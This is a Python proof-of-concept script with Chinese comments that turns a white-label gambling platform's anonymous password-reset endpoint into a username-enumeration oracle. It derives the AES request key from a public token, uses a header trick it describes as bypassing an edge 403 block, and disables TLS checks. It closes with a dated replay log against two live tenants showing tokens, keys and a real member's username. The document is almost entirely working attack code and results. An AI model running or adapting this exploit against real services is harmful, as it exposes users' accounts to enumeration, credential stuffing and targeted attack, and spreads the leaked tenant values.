#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
WG-lobby 系白标资金盘 /hall/api/member/user/notLogin/resetPasswd
匿名账号存在性 oracle：4020「当前页面过期」= 账号存在 / 2006「参数异常」= 不存在

用法:
  python3 poc.py https://<TENANT_HOST> <siteCode> <currency> [username ...]
  例: python3 poc.py https://<real-backend> 1579 USDT zz8812 zznotex77x9
      python3 poc.py https://<real-backend> 1090 CNY qassdu

注意:
  * 本机有系统代理时必须让代理不生效（本脚本 trust_env=False），否则会拿到代理页造成假 200。
  * 建议先用匿名 batchCreateAccount 现铸一个账号做阳性基线，再放不存在名做阴性基线。
  * body 只允许 username/password/time 三个字段，多一个字段服务端就回 2006。
"""
import base64
import hashlib
import json
import sys
import time

import requests
from Crypto.Cipher import AES

requests.packages.urllib3.disable_warnings()

HOST = (sys.argv[1] if len(sys.argv) > 1 else "https://<TENANT_HOST>").rstrip("/")
SITE = sys.argv[2] if len(sys.argv) > 2 else "1579"
CURRENCY = sys.argv[3] if len(sys.argv) > 3 else "USDT"

PATH_SYS = "/hall/api/gohal/getSysInfo"
PATH_RESET = "/hall/api/member/user/notLogin/resetPasswd"

IV = b"5421698523412578"  # 同系固定 IV
DEFAULT_KEY = b"46233ef7d5e864a0"  # siteCode 1579 实测派生值（等价于下面的派生式）

S = requests.Session()
S.trust_env = False  # 不走系统代理


def get_static_token():
    r = S.get(HOST + PATH_SYS,
              params={"now": int(time.time()), "os_type": 2},
              headers={"siteCode": SITE, "currency": CURRENCY},
              verify=False, timeout=20)
    r.raise_for_status()
    return r.json().get("data", {}).get("token", "")


def derive_key(token):
    """k1 = md5(staticToken + md5hex(staticToken))[2:18] -> 16B ASCII"""
    h = hashlib.md5(token.encode()).hexdigest()
    return hashlib.md5((token + h).encode()).hexdigest()[2:18].encode()


def enc_pkcs7(plain: str, key: bytes) -> str:
    raw = plain.encode()
    padlen = 16 - len(raw) % 16
    raw += bytes([padlen]) * padlen
    return base64.b64encode(AES.new(key, AES.MODE_CBC, IV).encrypt(raw)).decode()


def probe(username, token, key):
    body = json.dumps({"username": username,
                       "password": "Qq123456",
                       "time": int(time.time())},
                      separators=(",", ":"))
    headers = {
        "siteCode": SITE,
        "currency": CURRENCY,
        "token": token,                 # 公开 staticToken，不是用户凭据
        "x-version": "9",               # 关键：绕过边缘「POST+敏感路径」403
        "x-data-mode": "json_cipher",   # resetPasswd 实测用 json_cipher
        "Content-Type": "application/json",
    }
    r = S.post(HOST + PATH_RESET, data=enc_pkcs7(body, key),
               headers=headers, verify=False, timeout=20)
    code = None
    try:
        code = r.json().get("code")
    except Exception:
        pass
    return r.status_code, code, r.text.strip()


def classify(code):
    if code == 4020:
        return "EXISTS(账号存在, 卡页面态)"
    if code == 2006:
        return "NOT-EXISTS(参数异常)"
    return "UNKNOWN"


def main():
    token = get_static_token()
    if not token:
        print("[!] getSysInfo 未返回 data.token，检查 siteCode/currency 或请求是否被代理污染")
        return
    key = derive_key(token)
    print(f"[*] siteCode={SITE} currency={CURRENCY} staticToken={token}")
    print(f"[*] k1 = {key.decode()}")

    users = sys.argv[4:] or ["zznotex77x9"]
    for u in users:
        sc, code, txt = probe(u, token, key)
        print(f"[-] username={u:<20} HTTP {sc} code={code} {classify(code)} | {txt[:160]}")
        time.sleep(3)  # 同账号高频会衰减为 2006，串行 + 间隔


if __name__ == "__main__":
    main()

# ============================================================================
# 实测回放（2026-11-10，task#14 / finding 895，两租户）
# ----------------------------------------------------------------------------
# siteCode 1579 / USDT，staticToken=b2e3d672-9d88-47a7-81b4-9d7ffc62054f
#   k1 = 46233ef7d5e864a0
#   username=zz8812（真实会员）
#     200 {"errorCode":41034020,"code":4020,"msg":"当前页面过期，请返回重新填写"}
#   username=zz8813 / zz2999 / zza5hj2uv6tn / admin / 123456 -> 同为 4020
#   现场匿名 batchCreateAccount 新铸 qaj5ho -> 首次 4020，重复仍 4020
#   username=zznotex77x9 / 随机名
#     200 {"errorCode":41032006,"code":2006,"msg":"参数异常"}
#
# siteCode 1090 / CNY，staticToken=0218987b-d327-4cfe-99c8-8aa229bee5b0
#   现场匿名 batchCreateAccount 新铸 qassdu
#     200 {"errorCode":41034020,"code":4020,"msg":"当前页面过期，请返回重新填写",
#          "version":"v2.12.0"}  （首次即 4020，重复仍 4020）
#   不存在名 -> 2006，与 1579 一致。
#
# 字段白名单验证：body 加 code/key/ticket/pageKey 任一字段 -> 立刻回 2006，
#   说明 4020 不是字段畸形造成的，而是真的走完了参数+账号校验。
# ============================================================================